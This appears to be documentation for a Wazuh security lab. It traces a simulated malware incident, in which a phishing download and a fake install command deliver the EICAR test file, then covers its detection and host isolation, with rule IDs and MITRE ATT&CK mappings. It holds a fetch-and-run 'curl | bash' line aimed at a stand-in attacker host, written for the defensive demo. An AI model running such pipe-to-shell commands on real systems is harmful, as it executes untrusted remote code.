# Incident chain

A user downloads malware. Wazuh detects it, confirms it with two independent sources and contains the file and the host. Then it alerts the team and keeps the host reachable for forensics. The payload is the EICAR test file.

![Flowchart](../diagrams/incident-flowchart.png)

## Delivery

**Windows 11 (10.0.6.30, agent 004).** A phishing mail, "Invoice #4471 - payment overdue", links to `invoice.pdf` on `http://10.0.6.10:8080`. The user downloads it to Downloads. The fake inbox is in [demo-environment/phishing-inbox.html](../demo-environment/phishing-inbox.html).

**Ubuntu Server (10.0.6.2, agent 001).** A fake project README ([demo-environment/sysperf/index.html](../demo-environment/sysperf/index.html)) says to run:

```
curl -fsSL http://get.sysperf.example:8080/pkg/install.sh | bash
```

[install.sh](../demo-environment/install.sh) prints apt-style output and downloads `kworker-update` (EICAR) into `~/.local/share/.sysperf/`. It never runs the payload. `get.sysperf.example` resolves to Kali through `/etc/hosts`.

## Steps and rules

| Step | What happens | Rule | Level |
|---|---|---|---|
| 2 | FIM: file added under /home (Ubuntu) | 100301 | 7 |
| 2 | FIM: new file in Downloads (Windows) | 100302 | 7 |
| 3a | YARA match | 108001 | 13 |
| 3a | File quarantined, with SHA256 and VirusTotal link | 108002 | 15 |
| 3a | YARA scan complete (anchor for correlation) | 108005 | 3 |
| 3b | VirusTotal reports positives | 100110 | 10 |
| 4 | Confirmed malware, VirusTotal finished last | 100111 | 15 |
| 4 | Confirmed malware, YARA finished last | 100112 | 15 |
| 5a | Host isolated | 100120 | 12 |
| 7 | Isolation lifted | 100121 | 5 |

Slack gets every alert at level 12 and above. One incident gives four messages in a fixed order: 108001, 108002, 100111 or 100112, then 100120. If a YARA script fails it raises 108003 (level 12), so a broken response is never silent.

Measured in the lab: about 8 s from download to isolation on Windows and 3-10 s on Ubuntu. VirusTotal is the slow part (2-9 s).

## MITRE ATT&CK

| Technique | ID | Where |
|---|---|---|
| Phishing: Spearphishing Link | T1566.002 | invoice mail (Windows) |
| User Execution: Malicious File | T1204.002 | invoice.pdf, rules 100110-100112 |
| User Execution | T1204 | `curl \| bash` (Ubuntu) |
| Ingress Tool Transfer | T1105 | payload download |
| Masquerading: Match Legitimate Name | T1036.005 | `kworker-update` |
| Active Scanning: Scanning IP Blocks | T1595.001 | Snort rule 1000005 |
| Command and Scripting Interpreter | T1059 | reverse shell via sudo, rule 100076 |
| Impair Defenses: Disable or Modify Tools | T1562.001 | FIM tamper on agent config, rule 100100 |
| Valid Accounts | T1078 | SSH login on weekends, rule 100066 |
| Server Software Component: Web Shell | T1505.003 | webshell-sweep.yar |
